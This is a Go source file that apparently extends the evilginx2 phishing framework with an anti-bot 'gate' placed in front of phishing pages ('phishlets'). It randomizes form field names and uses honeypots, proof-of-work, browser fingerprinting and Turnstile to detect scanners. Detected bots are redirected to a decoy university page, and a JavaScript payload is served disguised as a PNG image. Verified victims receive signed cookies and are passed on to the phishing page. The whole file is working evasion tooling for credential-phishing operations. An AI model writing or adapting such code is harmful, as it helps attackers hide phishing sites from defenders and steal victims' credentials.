package core

import (
	"bytes"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"text/template"
	"time"

	"github.com/elazarl/goproxy"
	"github.com/kgretzky/evilginx2/log"
)

const (
	minGateWaitMs         int64  = 3000
	powTarget             uint32 = 0x00ffffff
	defaultBotRedirectURL        = "https://masonanthony.edu/student-programs/manicuring/"
)

type VerifyResult struct {
	Redirect string
	Cookies  []*http.Cookie
}

type gateFields struct {
	sig   string
	hp    string
	proof string
	ts    string
	fp    string
	decoy string
	form  string
	btn   string
	hint  string
}

type challengeEntry struct {
	token      string
	nonce      string
	issuedMs   int64
	expires    time.Time
	assetToken string
	fields     gateFields
}

type Gate struct {
	secret       []byte
	botRedirect  string
	tokenStore   *TokenStore
	keyStore     *KeyStore
	powEnabled   bool
	fpEnabled    bool
	turnstile    string
	turnstileKey string

	verifyPrefix string
	assetBase    string
	pageTemplate *template.Template
	challengeMu  sync.Mutex
	challenges   map[string]*challengeEntry
}

type gatePageData struct {
	Form         string
	Action       string
	SigName      string
	SigValue     string
	HpName       string
	HpId         string
	ExtraHidden  string
	ExtraScripts string
	DecoyId      string
	BtnId        string
	HintId       string
	AssetURL     string
}

func randomName() string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return "_" + hex.EncodeToString(b)
}

func mintGateFields() gateFields {
	return gateFields{
		sig:   randomName(),
		hp:    randomName(),
		proof: randomName(),
		ts:    randomName(),
		fp:    randomName(),
		decoy: randomName(),
		form:  randomName(),
		btn:   randomName(),
		hint:  randomName(),
	}
}

func NewGate(ts *TokenStore, ks *KeyStore) *Gate {
	s := make([]byte, 32)
	_, _ = rand.Read(s)

	prefix := make([]byte, 8)
	_, _ = rand.Read(prefix)

	redirectURL := strings.TrimSpace(os.Getenv("BOT_REDIRECT_URL"))
	if redirectURL == "" {
		redirectURL = defaultBotRedirectURL
	}

	g := &Gate{
		secret:       s,
		botRedirect:  redirectURL,
		tokenStore:   ts,
		keyStore:     ks,
		powEnabled:   os.Getenv("GATE_POW") != "0",
		fpEnabled:    os.Getenv("GATE_FP") == "1",
		verifyPrefix: "/g" + hex.EncodeToString(prefix),
		assetBase:    "/assets/v/" + hex.EncodeToString(prefix),
		challenges:   make(map[string]*challengeEntry),
	}
	if v := os.Getenv("TURNSTILE_SECRET"); v != "" {
		g.turnstile = v
		g.turnstileKey = os.Getenv("TURNSTILE_SITEKEY")
	}

	tmplPath := os.Getenv("GATE_HTML")
	if tmplPath == "" {
		tmplPath = "/root/mgnum/.config/html/gate.html"
	}
	tmplBytes, err := os.ReadFile(tmplPath)
	if err != nil {
		log.Error("gate: read template %s: %v", tmplPath, err)
	}
	tmpl, err := template.New("gate").Parse(string(tmplBytes))
	if err != nil {
		log.Error("gate: parse template %s: %v", tmplPath, err)
	}
	g.pageTemplate = tmpl

	return g
}


func (g *Gate) SetBotRedirectURL(targetURL string) {
	if trimmed := strings.TrimSpace(targetURL); trimmed != "" {
		g.botRedirect = trimmed
	}
}

func (g *Gate) ServeChallenge(req *http.Request, token string) *http.Response {
	if g.tokenStore.State(token) != tokenPending {
		return nil
	}

	nonce := randomNonce()
	issuedMs := time.Now().UnixMilli()
	sig := g.signChallenge(token, nonce, issuedMs)

	slugBytes := make([]byte, 12)
	_, _ = rand.Read(slugBytes)
	slug := hex.EncodeToString(slugBytes)

	assetTokBytes := make([]byte, 8)
	_, _ = rand.Read(assetTokBytes)
	assetTok := hex.EncodeToString(assetTokBytes)
	assetURL := g.assetBase + "/" + assetTok + ".png"

	fields := mintGateFields()

	g.challengeMu.Lock()
	now := time.Now()
	for k, e := range g.challenges {
		if now.After(e.expires) {
			delete(g.challenges, k)
		}
	}
	g.challenges[slug] = &challengeEntry{
		token:      token,
		nonce:      nonce,
		issuedMs:   issuedMs,
		expires:    now.Add(5 * time.Minute),
		assetToken: assetTok,
		fields:     fields,
	}
	g.challengeMu.Unlock()

	action := g.verifyPrefix + "/" + slug

	var extraHidden, extraScripts string

	if g.turnstile != "" {
		extraHidden = fmt.Sprintf(`<input type="hidden" name="%s" id="%s" value=""><div id="%s"></div>`,
			fields.ts, fields.ts, fields.ts)
		extraScripts = fmt.Sprintf(`<script src="https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit" async defer></script><script>window.addEventListener("load",function(){if(!window.turnstile)return;turnstile.render("#%s",{sitekey:%q,callback:function(tok){document.getElementById(%q).value=tok;}});});</script>`,
			fields.ts, g.turnstileKey, fields.ts)
	} else {
		if g.powEnabled {
			extraHidden += fmt.Sprintf(`<input type="hidden" name="%s" id="%s" value="">`,
				fields.proof, fields.proof)
			extraScripts += fmt.Sprintf(`<script>(async function(){const enc=new TextEncoder();const nonce=%q;const target=%d;let n=0;while(n<50000000){const buf=await crypto.subtle.digest("SHA-256",enc.encode(nonce+":"+n));if(new DataView(buf).getUint32(0)<target){document.getElementById(%q).value=String(n);return;}n++;}})();</script>`,
				nonce, powTarget, fields.proof)
		}
		if g.fpEnabled {
			extraHidden += fmt.Sprintf(`<input type="hidden" name="%s" id="%s" value="">`,
				fields.fp, fields.fp)
			extraScripts += fmt.Sprintf(`<script>(function(){try{const gl=document.createElement("canvas").getContext("webgl");const dbg=gl&&gl.getExtension("WEBGL_debug_renderer_info");const fp={wd:navigator.webdriver===true,gl:dbg?dbg.getParameter(dbg.UNMASKED_RENDERER_WEBGL):"",sw:screen.width,sh:screen.height,tz:Intl.DateTimeFormat().resolvedOptions().timeZone,lang:navigator.language,hc:navigator.hardwareConcurrency||0,touch:"ontouchstart" in window};document.getElementById(%q).value=btoa(JSON.stringify(fp));}catch(e){}})();</script>`,
				fields.fp, fields.fp)
		}
	}

	var bodyBuf bytes.Buffer
	if err := g.pageTemplate.Execute(&bodyBuf, gatePageData{
		Form:         fields.form,
		Action:       action,
		SigName:      fields.sig,
		SigValue:     sig,
		HpName:       fields.hp,
		HpId:         fields.hp,
		ExtraHidden:  extraHidden,
		ExtraScripts: extraScripts,
		DecoyId:      fields.decoy,
		BtnId:        fields.btn,
		HintId:       fields.hint,
		AssetURL:     assetURL,
	}); err != nil {
		log.Error("gate: render template: %v", err)
		return nil
	}
	body := bodyBuf.String()

	resp := goproxy.NewResponse(req, "text/html; charset=UTF-8", http.StatusOK, body)
	resp.Header.Set("Cache-Control", "no-store")
	resp.Header.Set("X-Frame-Options", "DENY")
	return resp
}

// gatePayloadTemplate is rendered per-request by ServeGateAsset with the
// live challenge's field names and the Gate's config. Nothing here is
// inlined into the HTML.
const gatePayloadTemplate = `(function () {
  var startPerf = performance.now();
  var minWait = @@MINWAIT@@;
  var botRedirect = "@@BOTREDIRECT@@";
  var requireTs = @@REQTS@@;
  var requireProof = @@REQPROOF@@;
  var requireFp = @@REQFP@@;
  var ids = {
    form: "@@FORM@@", hint: "@@HINT@@", btn: "@@BTN@@",
    decoy: "@@DECOY@@", hp: "@@HP@@",
    proof: "@@PROOF@@", ts: "@@TS@@", fp: "@@FP@@"
  };
  var hpBtn = document.getElementById(ids.decoy);
  var hpInput = document.getElementById(ids.hp);
  var form = document.getElementById(ids.form);
  var hint = document.getElementById(ids.hint);
  if (hpBtn && hpInput) {
    hpBtn.addEventListener("click", function () { hpInput.value = "1"; });
  }
  if (!form) { window.__gateLogicReady = true; return; }
  form.addEventListener("submit", function (e) {
    var elapsed = performance.now() - startPerf;
    if (hpInput && hpInput.value === "1") {
      e.preventDefault();
      if (hint) hint.textContent = "Verification did not pass.";
      return;
    }
    if (elapsed < minWait) {
      e.preventDefault();
      try { navigator.sendBeacon(form.action + "?bot=1", "1"); } catch (_) {}
      window.location.replace(botRedirect);
      return;
    }
    if (requireTs) {
      var ts = document.getElementById(ids.ts);
      if (!ts || !ts.value) { e.preventDefault(); if (hint) hint.textContent = "Verifying..."; return; }
    }
    if (requireProof) {
      var pf = document.getElementById(ids.proof);
      if (!pf || !pf.value) { e.preventDefault(); if (hint) hint.textContent = "Verifying..."; return; }
    }
    if (requireFp) {
      var f = document.getElementById(ids.fp);
      if (!f || !f.value) { e.preventDefault(); if (hint) hint.textContent = "Verifying..."; return; }
    }
  });
  window.__gateLogicReady = true;
})();`

func (g *Gate) ServeGateAsset(req *http.Request) *http.Response {
	prefix := g.assetBase + "/"
	const suffix = ".png"
	path := req.URL.Path
	if !strings.HasPrefix(path, prefix) || !strings.HasSuffix(path, suffix) {
		return nil
	}
	tok := path[len(prefix) : len(path)-len(suffix)]
	if len(tok) != 16 {
		return nil
	}

	now := time.Now()
	var entry *challengeEntry
	g.challengeMu.Lock()
	for _, e := range g.challenges {
		if e.assetToken == tok && now.Before(e.expires) {
			entry = e
			break
		}
	}
	g.challengeMu.Unlock()
	if entry == nil {
		return nil
	}

	rendered := strings.NewReplacer(
		"@@MINWAIT@@", strconv.FormatInt(minGateWaitMs, 10),
		"@@BOTREDIRECT@@", g.botRedirect,
		"@@REQTS@@", strconv.FormatBool(g.turnstile != ""),
		"@@REQPROOF@@", strconv.FormatBool(g.turnstile == "" && g.powEnabled),
		"@@REQFP@@", strconv.FormatBool(g.turnstile == "" && g.fpEnabled),
		"@@FORM@@", entry.fields.form,
		"@@HINT@@", entry.fields.hint,
		"@@BTN@@", entry.fields.btn,
		"@@DECOY@@", entry.fields.decoy,
		"@@HP@@", entry.fields.hp,
		"@@PROOF@@", entry.fields.proof,
		"@@TS@@", entry.fields.ts,
		"@@FP@@", entry.fields.fp,
	).Replace(gatePayloadTemplate)

	resp := goproxy.NewResponse(req, "image/png", http.StatusOK, rendered)
	resp.Header.Set("Cache-Control", "no-store, max-age=0")
	resp.Header.Set("X-Content-Type-Options", "nosniff")
	resp.Header.Set("Content-Disposition", "inline")
	return resp
}

func (g *Gate) Verify(r *http.Request, slug string, clientIP string) *VerifyResult {
	g.challengeMu.Lock()
	entry, ok := g.challenges[slug]
	if ok {
		delete(g.challenges, slug)
	}
	g.challengeMu.Unlock()
	if !ok || time.Now().After(entry.expires) {
		return nil
	}

	if err := r.ParseForm(); err != nil {
		return nil
	}

	if g.turnstile != "" {
		if !verifyTurnstile(g.turnstile, r.FormValue(entry.fields.ts), clientIP) {
			return nil
		}
	} else if g.powEnabled || g.fpEnabled {
		if g.powEnabled && !verifyPoW(entry.nonce, r.FormValue(entry.fields.proof)) {
			return nil
		}
		if g.fpEnabled && !verifyFingerprint(r.FormValue(entry.fields.fp)) {
			return nil
		}
	} else {
		return nil
	}

	token := entry.token
	cSig := r.FormValue(entry.fields.sig)
	hpHit := r.FormValue(entry.fields.hp)

	if cSig == "" {
		return nil
	}
	if hpHit == "1" {
		return nil
	}
	if g.tokenStore.State(token) != tokenPending {
		return nil
	}
	phishlet := g.tokenStore.Phishlet(token)
	if phishlet == "" {
		return nil
	}

	expectedSig := g.signChallenge(token, entry.nonce, entry.issuedMs)
	if !hmac.Equal([]byte(expectedSig), []byte(cSig)) {
		return nil
	}

	nowMs := time.Now().UnixMilli()
	if nowMs-entry.issuedMs < minGateWaitMs {
		return &VerifyResult{Redirect: g.botRedirect}
	}
	if nowMs-entry.issuedMs > 5*60*1000 {
		return nil
	}

	g.tokenStore.MarkGated(token)
	key := g.keyStore.Put(token)

	return &VerifyResult{
		Redirect: "/p/" + token,
		Cookies: []*http.Cookie{
			{Name: "__g", Value: g.signGateCookie(token, phishlet, clientIP),
				Path: "/p/", HttpOnly: true, Secure: true,
				SameSite: http.SameSiteLaxMode, MaxAge: 300},
			{Name: "__k", Value: base64.RawURLEncoding.EncodeToString(key),
				Path: "/p/", HttpOnly: false, Secure: true,
				SameSite: http.SameSiteLaxMode, MaxAge: 300},
		},
	}
}

func verifyPoW(nonce, proof string) bool {
	if proof == "" {
		return false
	}
	n, err := strconv.ParseUint(proof, 10, 64)
	if err != nil {
		return false
	}
	sum := sha256.Sum256([]byte(fmt.Sprintf("%s:%d", nonce, n)))
	return binary.BigEndian.Uint32(sum[:4]) < powTarget
}

func verifyFingerprint(fpB64 string) bool {
	if fpB64 == "" {
		return false
	}
	raw, err := base64.StdEncoding.DecodeString(fpB64)
	if err != nil {
		return false
	}
	var fp struct {
		WD    bool   `json:"wd"`
		GL    string `json:"gl"`
		SW    int    `json:"sw"`
		HC    int    `json:"hc"`
		Touch bool   `json:"touch"`
		TZ    string `json:"tz"`
		Lang  string `json:"lang"`
	}
	if json.Unmarshal(raw, &fp) != nil {
		return false
	}
	if fp.WD {
		return false
	}
	if fp.GL == "" {
		return false
	}
	if strings.Contains(strings.ToLower(fp.GL), "swiftshader") {
		return false
	}
	if fp.SW == 0 {
		return false
	}
	return true
}

func verifyTurnstile(secret, token, ip string) bool {
	if token == "" {
		return false
	}
	form := url.Values{}
	form.Set("secret", secret)
	form.Set("response", token)
	form.Set("remoteip", ip)
	resp, err := http.PostForm("https://challenges.cloudflare.com/turnstile/v0/siteverify", form)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	var out struct {
		Success bool `json:"success"`
	}
	json.NewDecoder(io.LimitReader(resp.Body, 4096)).Decode(&out)
	return out.Success
}

func (g *Gate) signChallenge(token, nonce string, issuedMs int64) string {
	msg := fmt.Sprintf("ch|%s|%s|%d", token, nonce, issuedMs)
	mac := hmac.New(sha256.New, g.secret)
	mac.Write([]byte(msg))
	return hex.EncodeToString(mac.Sum(nil))
}

func (g *Gate) signGateCookie(token, phishlet, ip string) string {
	exp := time.Now().Add(5 * time.Minute).Unix()
	msg := fmt.Sprintf("%s|%s|%s|%d", token, phishlet, ip, exp)
	mac := hmac.New(sha256.New, g.secret)
	mac.Write([]byte(msg))
	return msg + "|" + hex.EncodeToString(mac.Sum(nil))
}

func (g *Gate) hasValidGateCookie(r *http.Request, token, clientIP string) bool {
	c, err := r.Cookie("__g")
	if err != nil {
		return false
	}
	parts := strings.SplitN(c.Value, "|", 5)
	if len(parts) != 5 {
		return false
	}
	if parts[0] != token {
		return false
	}
	expUnix, err := strconv.ParseInt(parts[3], 10, 64)
	if err != nil || time.Now().Unix() > expUnix {
		return false
	}
	mac := hmac.New(sha256.New, g.secret)
	mac.Write([]byte(strings.Join(parts[:4], "|")))
	expected := hex.EncodeToString(mac.Sum(nil))
	if !hmac.Equal([]byte(expected), []byte(parts[4])) {
		return false
	}
	// soft fingerprint — log drift, do not gate on it.
	if parts[2] != clientIP {
	log.Info("gate: __g ip drift token=%.8s signed=%s current=%s", token, parts[2], clientIP)
}
	return true
}

func randomNonce() string {
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}